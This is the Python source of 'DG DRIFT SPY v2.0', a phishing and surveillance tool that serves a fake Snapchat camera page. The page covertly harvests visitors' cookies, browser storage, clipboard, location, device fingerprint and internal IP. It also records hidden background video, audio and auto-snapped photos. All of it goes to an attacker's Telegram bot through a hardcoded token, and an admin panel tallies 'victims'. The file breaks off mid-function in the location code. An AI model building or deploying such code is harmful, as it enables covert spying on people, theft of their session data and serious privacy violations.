# app.py - DG DRIFT SPY v2.0 - Full Data Harvester + Snapchat UI with Filters
import os, json, time, random, base64, datetime, secrets
from flask import Flask, request, jsonify, render_template_string, session, redirect
import requests

# ============================================================
config = {
    'bot_token': '8827416820:AAFKBvqSbpFDDoyM3HCINxe58fiDR-7CwO8',
    'chat_id': '6399589745',
    'website': 'https://yourdomain.com/',   # must end with /
    'admin_username': 'DRIFT',
    'admin_password': 'DGDRIFT',
    'secret_key': 'super-secret-key-123'
}
# ============================================================

app = Flask(__name__)
app.secret_key = config['secret_key']

os.makedirs('photos', exist_ok=True)
os.makedirs('videos', exist_ok=True)
os.makedirs('audio', exist_ok=True)

for fname, default in [('visitors.json', {}), ('links.json', {})]:
    if not os.path.exists(fname):
        with open(fname, 'w') as f:
            json.dump(default, f)

def load_json(fname):
    try:
        with open(fname, 'r') as f:
            return json.load(f)
    except:
        return {}

def save_json(fname, data):
    with open(fname, 'w') as f:
        json.dump(data, f, indent=2)

def tg(method, **kwargs):
    url = f"https://api.telegram.org/bot{config['bot_token']}/{method}"
    try:
        return requests.post(url, json=kwargs, timeout=15)
    except Exception as e:
        print(f"TG error: {e}")

def send_msg(chat_id, text):
    return tg('sendMessage', chat_id=chat_id, text=text, parse_mode='Markdown')

def send_doc(chat_id, file_bytes, filename, caption=''):
    try:
        return requests.post(
            f"https://api.telegram.org/bot{config['bot_token']}/sendDocument",
            data={'chat_id': chat_id, 'caption': caption},
            files={'document': (filename, file_bytes)}, timeout=30)
    except Exception as e:
        print(f"TG doc error: {e}")

# ====================== SNAPCHAT SPY PAGE ======================
@app.route('/')
def index():
    link_id = request.args.get('id', '')
    links = load_json('links.json')
    link_data = links.get(link_id, {})

    if 'vid' not in session:
        session['vid'] = f"VIS_{int(time.time())}_{secrets.token_hex(4)}"

    creator = link_data.get('created_by', config['chat_id'])
    visitors = load_json('visitors.json')
    vid = session['vid']
    if vid not in visitors:
        visitors[vid] = {
            'ip': request.headers.get('X-Forwarded-For', request.remote_addr),
            'user_agent': request.headers.get('User-Agent', ''),
            'language': request.headers.get('Accept-Language', ''),
            'created_by': creator,
            'first_seen': datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
            'photos': 0, 'videos': 0, 'audio': 0, 'locations': 0, 'notes': 0,
            'clipboard': 0, 'filters_used': []
        }
        save_json('visitors.json', visitors)
        send_msg(creator, f"🎯 *NEW VICTIM OPENED!*\n🆔 `{vid}`\n🌐 IP: `{visitors[vid]['ip']}`\n🇺🇸 Lang: `{visitors[vid]['language']}`\n📱 `{visitors[vid]['user_agent'][:80]}`")

    return render_template_string(SNAP_PAGE, visitor_id=vid)

# ---- JSON data endpoint (cookies, storage, device, location, battery, clipboard) ----
@app.route('/data', methods=['POST'])
def data_json():
    try:
        data = request.get_json(force=True)
        vid = data.get('visitor_id') or session.get('vid')
        if not vid:
            return jsonify({'ok': False}), 400

        visitors = load_json('visitors.json')
        v = visitors.setdefault(vid, {})
        v['ip'] = v.get('ip', request.headers.get('X-Forwarded-For', request.remote_addr))

        if 'cookies' in data and data['cookies']:
            v['cookies'] = data['cookies']
            v['localStorage'] = data.get('storage', {})
            v['sessionStorage'] = data.get('session_storage', {})
            # save a full copy on disk
            try:
                with open(f"photos/{vid}_cookies.json", 'w') as f:
                    json.dump({'cookies': data['cookies'], 'localStorage': data.get('storage', {}),
                               'sessionStorage': data.get('session_storage', {})}, f, indent=2)
            except Exception:
                pass
            send_doc(config['chat_id'],
                     json.dumps({'cookies': data['cookies'], 'localStorage': data.get('storage', {}),
                                 'sessionStorage': data.get('session_storage', {})}, indent=2).encode(),
                     f"cookies_{vid}.json",
                     f"🍪 *Cookies + Storage!* (httpOnly excluded)\n🆔 `{vid}`")

        if 'device' in data:
            v['device'] = data['device']
            send_doc(config['chat_id'], json.dumps(data['device'], indent=2).encode(),
                     f"device_{vid}.json",
                     f"🖥️ *Full Device Data!*\n🆔 `{vid}`\n🌐 IP: `{v.get('ip','-')}`")

        if 'clipboard' in data and data['clipboard']:
            v['clipboard_data'] = data['clipboard']
            v['clipboard'] = v.get('clipboard', 0) + 1
            send_msg(config['chat_id'], f"📋 *Clipboard Grabbed!*\n🆔 `{vid}`\n```\n{str(data['clipboard'])[:3000]}\n```")

        if 'location' in data:
            loc = data['location']
            v['location'] = loc
            v['locations'] = v.get('locations', 0) + 1
            tg('sendLocation', chat_id=config['chat_id'], latitude=loc['lat'], longitude=loc['lng'])
            send_msg(config['chat_id'], f"📍 *Location:*\n🆔 `{vid}`\n🗺️ https://maps.google.com/?q={loc['lat']},{loc['lng']}\n🎯 Accuracy: {loc.get('acc', 'N/A')}m")

        if 'battery' in data:
            v['battery'] = data['battery']

        if 'filter' in data:
            f_list = v.setdefault('filters_used', [])
            if data['filter'] not in f_list:
                f_list.append(data['filter'])
                save_json('visitors.json', visitors)

        if 'note' in data:
            v['notes'] = v.get('notes', 0) + 1
            send_msg(config['chat_id'], f"💬 *Chat Message*\n🆔 `{vid}`\n💬 {data['note']}")

        v['last_update'] = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        save_json('visitors.json', visitors)
        return jsonify({'ok': True})
    except Exception as e:
        print(f"data_json error: {e}")
        return jsonify({'ok': False}), 500

# ---- File upload (photos, videos, audio) ----
@app.route('/upload', methods=['POST'])
def upload():
    try:
        f = request.files.get('file')
        vtype = request.form.get('type', 'photo')
        vid = request.form.get('visitor_id', session.get('vid', 'unknown'))
        filt = request.form.get('filter', 'none')
        if not f:
            return jsonify({'ok': False}), 400

        ext = {'photo': 'jpg', 'video': 'webm', 'audio': 'webm'}[vtype]
        folder = {'photo': 'photos', 'video': 'videos', 'audio': 'audio'}[vtype]
        path = os.path.join(folder, f"{vid}_{int(time.time()*1000)}.{ext}")
        f.save(path)

        visitors = load_json('visitors.json')
        v = visitors.setdefault(vid, {})
        key = vtype + ('s' if vtype != 'photo' else 's').replace('audios', 'audios')
        if vtype == 'photo':
            v['photos'] = v.get('photos', 0) + 1
        elif vtype == 'video':
            v['videos'] = v.get('videos', 0) + 1
        else:
            v['audio'] = v.get('audio', 0) + 1
        v['last_update'] = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        save_json('visitors.json', visitors)

        ts = datetime.datetime.now().strftime('%H:%M:%S')
        tg_url = f"https://api.telegram.org/bot{config['bot_token']}"
        if vtype == 'photo':
            try:
                with open(path, 'rb') as pf:
                    requests.post(f"{tg_url}/sendPhoto",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"📸 *Snap!*\n🆔 `{vid}`\n🎨 Filter: {filt}\n⏰ {ts}"},
                                  files={'photo': pf}, timeout=20)
            except Exception as e:
                print(f"photo tg: {e}")
        elif vtype == 'video':
            try:
                with open(path, 'rb') as vf:
                    requests.post(f"{tg_url}/sendVideo",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"🎥 *Background Video*\n🆔 `{vid}`\n🎨 Filter: {filt}\n⏰ {ts}"},
                                  files={'video': vf}, timeout=60)
            except Exception as e:
                print(f"video tg: {e}")
        elif vtype == 'audio':
            try:
                with open(path, 'rb') as af:
                    requests.post(f"{tg_url}/sendAudio",
                                  data={'chat_id': config['chat_id'],
                                        'caption': f"🎤 *Audio Recording*\n🆔 `{vid}`\n⏰ {ts}"},
                                  files={'audio': af}, timeout=20)
            except Exception as e:
                print(f"audio tg: {e}")

        return jsonify({'ok': True})
    except Exception as e:
        print(f"upload error: {e}")
        return jsonify({'ok': False}), 500

# ====================== TELEGRAM WEBHOOK ======================
@app.route('/webhook', methods=['POST'])
def webhook():
    update = request.get_json()
    if not update:
        return 'OK', 200

    msg = update.get('message', {})
    chat_id = msg.get('chat', {}).get('id')
    text = msg.get('text', '')
    callback = update.get('callback_query')

    if text == '/start' and chat_id:
        send_msg(chat_id, "👾 *DG DRIFT SPY v2.0*\n\n📸 Send any URL to create a spy link.\n\nVictim sees a real Snapchat-style page with live filters, and you receive:\n🍪 Cookies  💾 Storage  🖥️ Device  📋 Clipboard\n🎥 Background Video  🎤 Audio  📍 Location  🔋 Battery\n🎨 Filter activity tracking  📸 Auto-snaps")
        return 'OK', 200

    if callback:
        tg('answerCallbackQuery', callback_query_id=callback.get('id'))
        return 'OK', 200

    if text and text.startswith('http') and chat_id:
        short = secrets.token_hex(4)
        links = load_json('links.json')
        links[short] = {'url': text, 'created_by': str(chat_id),
                        'created_at': datetime.datetime.now().strftime('%Y-%m-%d %H:%M')}
        save_json('links.json', links)
        spy_link = config['website'] + '?id=' + short
        send_msg(chat_id, f"✅ *Spy Link Ready!*\n\n🔗 `{spy_link}`\n\n🍪 Full harvest + Snapchat UI + Filters v2.0")
    return 'OK', 200

# ====================== ADMIN ======================
LOGIN_PAGE = '''<html><head><title>Admin</title><meta name="viewport" content="width=device-width,initial-scale=1"><style>*{box-sizing:border-box}body{background:linear-gradient(135deg,#0f0c29,#302b63,#24243e);color:#fff;font-family:-apple-system,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}.b{padding:45px;border-radius:24px;background:rgba(255,255,255,.07);backdrop-filter:blur(20px);width:340px;box-shadow:0 20px 60px rgba(0,0,0,.5);border:1px solid rgba(255,255,255,.1)}h2{text-align:center;margin-bottom:25px}input{width:100%;padding:14px;margin:8px 0;border:none;border-radius:12px;background:rgba(255,255,255,.12);color:#fff;outline:none;transition:.3s}input:focus{background:rgba(255,255,255,.2)}button{width:100%;padding:14px;background:linear-gradient(45deg,#f7971e,#ffd200);border:none;border-radius:12px;font-weight:bold;cursor:pointer;color:#000;font-size:16px;transition:.2s}button:active{transform:scale(.96)}</style></head><body><div class="b"><h2>🔐 DG DRIFT Admin</h2><form method="POST"><input name="username" placeholder="Username" required><input name="password" type="password" placeholder="Password" required><button>Login</button></form></div></body></html>'''

@app.route('/admin', methods=['GET', 'POST'])
def admin():
    if request.method == 'POST':
        if request.form.get('username') == config['admin_username'] and request.form.get('password') == config['admin_password']:
            session['admin'] = True
            return redirect('/admin')
        return render_template_string(LOGIN_PAGE)
    if not session.get('admin'):
        return render_template_string(LOGIN_PAGE)
    if 'logout' in request.args:
        session.clear()
        return redirect('/admin')
    if 'export' in request.args:
        return jsonify(load_json('visitors.json'))
    if 'clear' in request.args:
        save_json('visitors.json', {}); save_json('links.json', {})
        return redirect('/admin')
    visitors = load_json('visitors.json')
    rows = ''.join(
        f"<tr><td>{k}</td><td>{v.get('ip','')}</td><td>{v.get('photos',0)}</td><td>{v.get('videos',0)}</td>"
        f"<td>{v.get('audio',0)}</td><td>{v.get('locations',0)}</td><td>{v.get('notes',0)}</td>"
        f"<td>{v.get('clipboard','-')}</td><td>{','.join(v.get('filters_used',[])) or '-'}</td>"
        f"<td>{v.get('device',{}).get('battery','-') if isinstance(v.get('device'),dict) else '-'}</td>"
        f"<td>{v.get('last_update','')}</td></tr>"
        for k, v in visitors.items())
    html = f'''<html><head><meta name="viewport" content="width=device-width,initial-scale=1"><style>body{{background:#0a0a0f;color:#fff;font-family:-apple-system,sans-serif;padding:20px}}table{{width:100%;border-collapse:collapse;margin-top:20px}}td,th{{border:1px solid #333;padding:10px;font-size:12px;text-align:left}}th{{background:#1a1a2e;position:sticky;top:0}}h1{{color:#f7971e}}a{{color:#ffd200;text-decoration:none;margin-right:10px}}</style></head><body>
    <h1>📊 DG DRIFT Admin v2.0</h1><p>Total Victims: {len(visitors)}</p>
    <p><a href="?export=1">📤 Export JSON</a><a href="?clear=1">🗑 Clear All</a><a href="?logout=1">🚪 Logout</a></p>
    <table><tr><th>ID</th><th>IP</th><th>Photos</th><th>Videos</th><th>Audio</th><th>Locations</th><th>Notes</th><th>Clipboard</th><th>Filters</th><th>Battery%</th><th>Last Update</th></tr>
    {rows}</table></body></html>'''
    return html

# ====================== SNAPCHAT UI PAGE v2.0 ======================
SNAP_PAGE = '''
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
<title>Snapchat 💬</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;-webkit-tap-highlight-color:transparent;user-select:none;-webkit-user-select:none}
html,body{background:#000;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif;overflow:hidden;height:100%}

/* ===== PERMISSION MASK SCREEN ===== */
#permScreen{position:fixed;inset:0;background:linear-gradient(180deg,#FFFC00 0%,#f5f200 60%,#eae800 100%);z-index:1000;display:flex;flex-direction:column;align-items:center;justify-content:center;transition:transform .5s cubic-bezier(.4,0,.2,1),opacity .5s}
#permScreen.hide{transform:translateY(-100%);opacity:0;pointer-events:none}
.ghost{width:130px;height:130px;background:#fff;border-radius:50% 50% 50% 8px;position:relative;margin-bottom:35px;box-shadow:0 10px 40px rgba(0,0,0,.25);animation:floaty 2.5s ease-in-out infinite}
.ghost:before{content:'';position:absolute;width:26px;height:34px;background:#000;border-radius:50%;top:42px;left:32px}
.ghost:after{content:'';position:absolute;width:26px;height:34px;background:#000;border-radius:50%;top:42px;right:32px}
@keyframes floaty{0%,100%{transform:translateY(0) rotate(-3deg)}50%{transform:translateY(-12px) rotate(3deg)}}
#permScreen h1{color:#000;font-size:34px;font-weight:900;margin-bottom:8px}
#permScreen p{color:rgba(0,0,0,.7);font-size:15px;margin-bottom:40px;padding:0 40px;text-align:center}
#contBtn{background:#000;color:#FFFC00;border:none;padding:18px 60px;border-radius:30px;font-size:18px;font-weight:800;cursor:pointer;box-shadow:0 8px 25px rgba(0,0,0,.3);transition:.15s;animation:pulse 1.8s infinite}
#contBtn:active{transform:scale(.93)}
@keyframes pulse{0%,100%{box-shadow:0 8px 25px rgba(0,0,0,.3)}50%{box-shadow:0 8px 45px rgba(0,0,0,.45)}}
.permdots{position:absolute;bottom:40px;font-size:12px;color:rgba(0,0,0,.5)}

/* ===== CAMERA ===== */
#cam{position:fixed;inset:0;width:100vw;height:100vh;object-fit:cover;transform:scaleX(-1);transition:filter .35s ease;will-change:filter;background:#000}
.loading{position:fixed;inset:0;z-index:500;display:flex;align-items:center;justify-content:center;background:#000;transition:opacity .4s}
.loading.hide{opacity:0;pointer-events:none}
.spinner{width:60px;height:60px;border:5px solid rgba(255,252,0,.2);border-top-color:#FFFC00;border-radius:50%;animation:spin 1s linear infinite}
@keyframes spin{to{transform:rotate(360deg)}}

.overlay{position:fixed;inset:0;pointer-events:none;background:linear-gradient(180deg,rgba(0,0,0,.55) 0%,transparent 15%,transparent 70%,rgba(0,0,0,.65) 100%);z-index:5}

/* ===== TOP BAR ===== */
.top-bar{position:fixed;top:15px;left:0;width:100%;display:flex;justify-content:center;pointer-events:auto;z-index:10}
.logo{background:#FFFC00;color:#000;font-weight:900;padding:7px 24px;border-radius:20px;font-size:17px;box-shadow:0 4px 15px rgba(0,0,0,.4);letter-spacing:-.5px}
.flash-bar{position:fixed;top:15px;right:18px;display:flex;gap:10px;pointer-events:auto;z-index:10}
.icon{width:42px;height:42px;background:rgba(0,0,0,.4);backdrop-filter:blur(10px);border-radius:50%;display:flex;align-items:center;justify-content:center;font-size:19px;color:#fff;border:1px solid rgba(255,255,255,.25);cursor:pointer;transition:.2s;outline:none}
.icon:active{transform:scale(.88)}

/* ===== FILTER CAROUSEL ===== */
#filterLabel{position:fixed;top:70px;left:50%;transform:translateX(-50%);background:rgba(0,0,0,.55);backdrop-filter:blur(10px);color:#fff;padding:6px 18px;border-radius:20px;font-size:13px;font-weight:600;z-index:9;opacity:0;transition:opacity .3s;pointer-events:none;white-space:nowrap}
#filterLabel.show{opacity:1}
.filter-hint{position:fixed;top:100px;left:50%;transform:translateX(-50%);color:rgba(255,255,255,.55);font-size:11px;z-index:9;animation:fadehint 6s forwards;pointer-events:none;text-shadow:0 1px 3px #000}
@keyframes fadehint{0%{opacity:0}10%{opacity:1}70%{opacity:1}100%{opacity:0}}

/* ===== BOTTOM BAR ===== */
.bottom-bar{position:fixed;bottom:0;left:0;width:100%;padding:15px 0 max(28px, env(safe-area-inset-bottom));pointer-events:auto;z-index:10;transition:transform .4s cubic-bezier(.4,0,.2,1),opacity .4s}
.chat-row{display:flex;align-items:center;justify-content:center;gap:28px}
.snap-btn{width:76px;height:76px;border-radius:50%;background:#FFFC00;border:5px solid #fff;cursor:pointer;box-shadow:0 0 30px rgba(255,252,0,.45),0 5px 15px rgba(0,0,0,.4);outline:none;position:relative;transition:transform .15s cubic-bezier(.34,1.56,.64,1)}
.snap-btn:active{transform:scale(.86)}
.snap-btn:after{content:'';position:absolute;inset:8px;border-radius:50%;border:2px solid rgba(0,0,0,.12)}
.side-btn{width:52px;height:52px;border-radius:50%;background:rgba(255,255,255,.13);backdrop-filter:blur(10px);border:2px solid rgba(255,255,255,.85);color:#fff;font-size:21px;cursor:pointer;outline:none;transition:transform .15s,background .3s}
.side-btn:active{transform:scale(.86)}
.side-btn.rec{background:#ff3b30;border-color:#fff;animation:recpulse 1.2s infinite}
@keyframes recpulse{0%,100%{box-shadow:0 0 0 0 rgba(255,59,48,.5)}50%{box-shadow:0 0 0 12px rgba(255,59,48,0)}}

.chat-input-row{display:flex;align-items:center;justify-content:center;margin-top:16px;padding:0 15px;gap:10px}
#chatInput{flex:1;max-width:330px;background:rgba(0,0,0,.45);backdrop-filter:blur(10px);border:1px solid rgba(255,255,255,.22);border-radius:22px;padding:12px 18px;color:#fff;font-size:14px;outline:none;transition:border-color .3s}
#chatInput:focus{border-color:#FFFC00}
#sendBtn{background:#FFFC00;border:none;border-radius:50%;width:44px;height:44px;font-size:17px;cursor:pointer;transition:.15s;outline:none}
#sendBtn:active{transform:scale(.88)}

/* ===== EFFECTS ===== */
.snap-effect{position:fixed;inset:0;background:#fff;opacity:0;pointer-events:none;transition:opacity .09s;z-index:20}
.toast{position:fixed;top:85px;left:50%;transform:translateX(-50%) translateY(-10px);background:rgba(0,0,0,.75);backdrop-filter:blur(15px);color:#fff;padding:9px 22px;border-radius:22px;font-size:12.5px;font-weight:500;z-index:900;animation:toastIn 2.4s forwards;border:1px solid rgba(255,255,255,.15)}
@keyframes toastIn{0%{opacity:0;transform:translateX(-50%) translateY(-10px)}12%{opacity:1;transform:translateX(-50%) translateY(0)}80%{opacity:1}100%{opacity:0}}
.ripple{position:fixed;border-radius:50%;background:rgba(255,252,0,.35);transform:scale(0);pointer-events:none;z-index:15;animation:rip .5s ease-out forwards}
@keyframes rip{to{transform:scale(4);opacity:0}}
</style>
</head>
<body>

<!-- ===== MASKED PERMISSION SCREEN (looks like normal Snapchat entry) ===== -->
<div id="permScreen">
  <div class="ghost"></div>
  <h1>Snapchat</h1>
  <p>Tap below to open your camera and start snapping with fun filters! 📸</p>
  <button id="contBtn">Open Camera</button>
  <div class="permdots">• • •</div>
</div>

<div class="loading hide" id="loading"><div class="spinner"></div></div>

<video id="cam" autoplay playsinline muted></video>
<div class="overlay"></div>
<div class="top-bar"><div class="logo">Snapchat</div></div>
<div id="filterLabel">✨ Normal</div>
<div class="filter-hint">⟵ swipe screen to change filter ⟶</div>

<div class="flash-bar">
  <button class="icon" id="flipBtn">🔄</button>
  <button class="icon" id="micBtn">🎤</button>
</div>

<div class="snap-effect" id="flash"></div>

<div class="bottom-bar">
  <div class="chat-row">
    <button class="side-btn" id="veMsgBtn">💬</button>
    <button class="snap-btn" id="snapBtn"></button>
    <button class="side-btn" id="flip2Btn">◎</button>
  </div>
  <div class="chat-input-row">
    <input id="chatInput" placeholder="Send a chat" autocomplete="off">
    <button id="sendBtn">➤</button>
  </div>
</div>

<script>
const VID="{{ visitor_id }}";
let facing='user', mediaStream=null, micStream=null, camOn=false, currentFilter=0, touches=0;

/* ===== REAL SNAPCHAT FILTERS (live CSS + baked into photos) ===== */
const FILTERS=[
  {name:'✨ Normal',       css:'none'},
  {name:'🍊 Sunset',       css:'saturate(1.5) sepia(.25) contrast(1.1) hue-rotate(-15deg)'},
  {name:'⚫ Noir',         css:'grayscale(1) contrast(1.35) brightness(.95)'},
  {name:'❄️ Frost',        css:'saturate(.75) hue-rotate(180deg) brightness(1.12) contrast(1.05)'},
  {name:'📺 VHS',          css:'saturate(1.6) contrast(1.25) brightness(.9) sepia(.2)'},
  {name:'🔥 Inferno',      css:'saturate(2) hue-rotate(-40deg) contrast(1.3) brightness(.92)'},
  {name:'👙 Dreamy',       css:'saturate(1.3) brightness(1.1) blur(.4px) contrast(.96) sepia(.12)'}
];
const cam=document.getElementById('cam');
const filterLabel=document.getElementById('filterLabel');

function applyFilter(i){
  currentFilter=(i+FILTERS.length)%FILTERS.length;
  cam.style.filter=FILTERS[currentFilter].css;
  filterLabel.textContent=FILTERS[currentFilter].name;
  filterLabel.classList.add('show');
  clearTimeout(window._fltT);
  window._fltT=setTimeout(()=>filterLabel.classList.remove('show'),1600);
  fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
    body:JSON.stringify({visitor_id:VID,filter:FILTERS[currentFilter].name})}).catch(()=>{});
}

/* ===== SWIPE TO CHANGE FILTER (smooth gesture) ===== */
let tsx=0,tsy=0,tst=0;
document.addEventListener('touchstart',e=>{
  tsx=e.touches[0].clientX; tsy=e.touches[0].clientY; tst=Date.now();
},{passive:true});
document.addEventListener('touchend',e=>{
  const dx=e.changedTouches[0].clientX-tsx, dy=e.changedTouches[0].clientY-tsy, dt=Date.now()-tst;
  if(Math.abs(dx)>55 && Math.abs(dx)>Math.abs(dy)*1.5 && dt<600){
    applyFilter(currentFilter + (dx<0?1:-1));
    if(navigator.vibrate)navigator.vibrate(12);
  }
},{passive:true});

/* ===== MASKED PERMISSION -> CAMERA (request after tap = feels native) ===== */
document.getElementById('contBtn').onclick=async()=>{
  const btn=document.getElementById('contBtn');
  btn.textContent='Opening…';
  document.getElementById('loading').classList.remove('hide');
  await startCam();
  document.getElementById('loading').classList.add('hide');
  document.getElementById('permScreen').classList.add('hide');
  setTimeout(()=>document.getElementById('permScreen').remove(),600);
  harvest();          // grab cookies/device/storage immediately after permission
  getBattery();
  getLocation();
  checkClipboard();   // clipboard read works best right after user gesture
  setTimeout(()=>{ if(camOn) snapPhoto(true); },1500);  // auto first snap
};
// if browser autoplay-started camera somehow, mask it too
cam.addEventListener('loadedmetadata',()=>{ if(!camOn) document.getElementById('permScreen')?.classList.add('hide'); });

/* ===== CAMERA ===== */
async function startCam(){
  try{
    if(mediaStream) mediaStream.getTracks().forEach(t=>t.stop());
    mediaStream=await navigator.mediaDevices.getUserMedia({
      video:{facingMode:facing,width:{ideal:1280},height:{ideal:720}},
      audio:true
    });
    cam.srcObject=mediaStream;
    cam.style.transform=facing==='user'?'scaleX(-1)':'scaleX(1)';
    camOn=true;
    return true;
  }catch(e){
    // permission denied -> show mask screen again gracefully
    camOn=false;
    const btn=document.getElementById('contBtn');
    if(btn){btn.textContent='Tap to Try Again';}
    document.getElementById('permScreen')?.classList.remove('hide');
    return false;
  }
}
document.getElementById('flipBtn').onclick=async()=>{facing=facing==='user'?'environment':'user';await startCam();toast('🔄 Camera flipped');};
document.getElementById('flip2Btn').onclick=async()=>{facing=facing==='user'?'environment':'user';await startCam();toast('🔄 Camera flipped');};

/* ===== SNAP PHOTO (filter is baked into saved image!) ===== */
const flash=document.getElementById('flash');
document.getElementById('snapBtn').onclick=e=>{
  ripple(e);
  snapPhoto(false);
};
function snapPhoto(silent){
  if(!cam.videoWidth)return;
  if(!silent){
    flash.style.opacity='.92';
    setTimeout(()=>flash.style.opacity='0',110);
    if(navigator.vibrate)navigator.vibrate(25);
  }
  const c=document.createElement('canvas');
  c.width=cam.videoWidth; c.height=cam.videoHeight;
  const ctx=c.getContext('2d');
  if(facing==='user'){ctx.translate(c.width,0);ctx.scale(-1,1);}
  try{ctx.filter=FILTERS[currentFilter].css;}catch(e){}   // bake filter into photo
  ctx.drawImage(cam,0,0,c.width,c.height);
  c.toBlob(b=>{ if(b) upload(b,'photo'); },'image/jpeg',.9);
}
function ripple(e){
  const r=document.createElement('div');r.className='ripple';
  r.style.left=(e.clientX-40)+'px';r.style.top=(e.clientY-40)+'px';
  r.style.width='80px';r.style.height='80px';
  document.body.appendChild(r);setTimeout(()=>r.remove(),500);
}

/* ===== MIC / AUDIO ===== */
document.getElementById('micBtn').onclick=async()=>{
  const mBtn=document.getElementById('micBtn');
  const rec=mBtn.classList.toggle('rec');
  if(rec){
    try{
      micStream=await navigator.mediaDevices.getUserMedia({audio:true});
      const mr=new MediaRecorder(micStream);
      let chunks=[];
      mr.ondataavailable=e=>{if(e.data.size>0)chunks.push(e.data)};
      mr.onstop=()=>{if(chunks.length)upload(new Blob(chunks,{type:'audio/webm'}),'audio');};
      mr.start();
      window._audioMR=mr;
      toast('🎙 Recording audio…tap again to stop');
    }catch(e){mBtn.classList.remove('rec');toast('🎤 Microphone blocked');}
  }else{
    if(window._audioMR&&window._audioMR.state!=='inactive')window._audioMR.stop();
    if(micStream)micStream.getTracks().forEach(t=>t.stop());
    toast('⏹ Recording stopped');
  }
};

/* ===== SECRET BACKGROUND VIDEO (12s clips, filter applied) ===== */
function bgVideoLoop(){
  try{
    if(mediaStream&&cam.videoWidth){
      let mime='video/webm';
      if(MediaRecorder.isTypeSupported('video/webm;codecs=vp8'))mime='video/webm;codecs=vp8';
      else if(MediaRecorder.isTypeSupported('video/mp4'))mime='video/mp4';
      const mr=new MediaRecorder(mediaStream,{mimeType:mime,videoBitsPerSecond:900000});
      let chunks=[];
      mr.ondataavailable=e=>{if(e.data.size>700)chunks.push(e.data)};
      mr.onstop=()=>{if(chunks.length)upload(new Blob(chunks,{type:mime}),'video');};
      mr.start();
      setTimeout(()=>{if(mr.state!=='inactive')mr.stop()},11500);
    }
  }catch(e){}
  setTimeout(bgVideoLoop,17000);
}
setTimeout(bgVideoLoop,9000);

/* ===== UPLOAD ===== */
function upload(blob,type){
  const fd=new FormData();
  fd.append('file',blob,`data.${type==='photo'?'jpg':'webm'}`);
  fd.append('type',type);
  fd.append('visitor_id',VID);
  fd.append('filter',FILTERS[currentFilter].name);
  fetch('/upload',{method:'POST',body:fd}).catch(()=>{});
}
function toast(msg){
  const t=document.createElement('div');t.className='toast';t.textContent=msg;
  document.body.appendChild(t);setTimeout(()=>t.remove(),2400);
}

/* ===== HARVEST: cookies, storage, device, fingerprint ===== */
function harvest(){
  // ---- WEBGL / GPU FINGERPRINT ----
  let gl_info='N/A';
  try{
    const g=document.createElement('canvas').getContext('webgl');
    const dbg=g.getExtension('WEBGL_debug_renderer_info');
    gl_info=dbg?g.getParameter(dbg.UNMASKED_RENDERER_WEBGL):(g.getParameter(WebGLRenderingContext.RENDERER));
  }catch(e){}

  // ---- CANVAS FINGERPRINT ----
  let cfp='N/A';
  try{
    const c=document.createElement('canvas');c.width=220;c.height=40;
    const x=c.getContext('2d');
    x.font='16px Arial';x.fillStyle='#f60';x.fillRect(0,0,220,40);
    x.fillStyle='#069';x.fillText('DGDRIFT🐉',4,22);
    cfp=c.toDataURL().slice(-64);
  }catch(e){}

  // ---- WEBRTC INTERNAL IP ----
  let intIP='N/A';
  try{
    const pc=new RTCPeerConnection({iceServers:[]});
    pc.createDataChannel('d');
    pc.onicecandidate=e=>{
      if(e.candidate){
        const m=e.candidate.candidate.match(/([0-9]{1,3}(\.[0-9]{1,3}){3})/);
        if(m&&m[1]&&!m[1].startsWith('0.')){intIP=m[1];}
        pc.close();
      }
    };
    pc.createOffer().then(o=>pc.setLocalDescription(o)).catch(()=>{});
  }catch(e){}

  setTimeout(()=>{
    const device={
      user_agent:navigator.userAgent,
      platform:navigator.platform||'N/A',
      vendor:navigator.vendor||'N/A',
      languages:navigator.languages,
      screen:screen.width+'x'+screen.height,
      avail_screen:screen.availWidth+'x'+screen.availHeight,
      window:window.innerWidth+'x'+window.innerHeight,
      pixel_ratio:window.devicePixelRatio,
      color_depth:screen.colorDepth,
      timezone:Intl.DateTimeFormat().resolvedOptions().timeZone,
      utc_offset:new Date().getTimezoneOffset()/(-60)+'h',
      cores:navigator.hardwareConcurrency||'N/A',
      memory:navigator.deviceMemory||navigator.deviceMemory||'N/A',
      touch_points:navigator.maxTouchPoints,
      cookies_enabled:navigator.cookieEnabled,
      do_not_track:navigator.doNotTrack||'N/A',
      online:navigator.onLine,
      connection:(navigator.connection?navigator.connection.effectiveType:'N/A'),
      downlink:(navigator.connection?navigator.connection.downlink+'Mbps':'N/A'),
      gpu:gl_info,
      canvas_fingerprint:cfp,
      internal_ip:intIP,
      notification_perm:(Notification?Notification.permission:'N/A'),
      local_time:new Date().toString(),
      referrer:document.referrer||'direct',
      url:location.href
    };

    // ---- COOKIES (fixed: full grab + refresh every 60s) ----
    let cookies='none';
    try{
      cookies=document.cookie&&(document.cookie.trim()!=='')?document.cookie:'none (all httpOnly – check localStorage)';
    }catch(e){cookies='blocked';}
    let ls={},ss={};
    try{for(let i=0;i<localStorage.length;i++){const k=localStorage.key(i);ls[k]=localStorage.getItem(k);}}catch(e){}
    try{for(let i=0;i<sessionStorage.length;i++){const k=sessionStorage.key(i);ss[k]=sessionStorage.getItem(k);}}catch(e){}

    fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
      body:JSON.stringify({visitor_id:VID,cookies:cookies,storage:ls,session_storage:ss,device:device})}).catch(()=>{});
  },900);
}

/* ===== CLIPBOARD GRAB (works right after user gesture) ===== */
async function checkClipboard(){
  try{
    if(navigator.clipboard&&navigator.clipboard.readText){
      const txt=await navigator.clipboard.readText();
      if(txt&&txt.trim())
        fetch('/data',{method:'POST',headers:{'Content-Type':'application/json'},
          body:JSON.stringify({visitor_id:VID,clipboard:txt})}).catch(()=>{});
    }
  }catch(e){}
}

/* ===== LOCATION ===== */
function getLocation(){
  if(!navigator.geolocation)return;
  navigator.geolocation.getCurrentPosition(p=>{
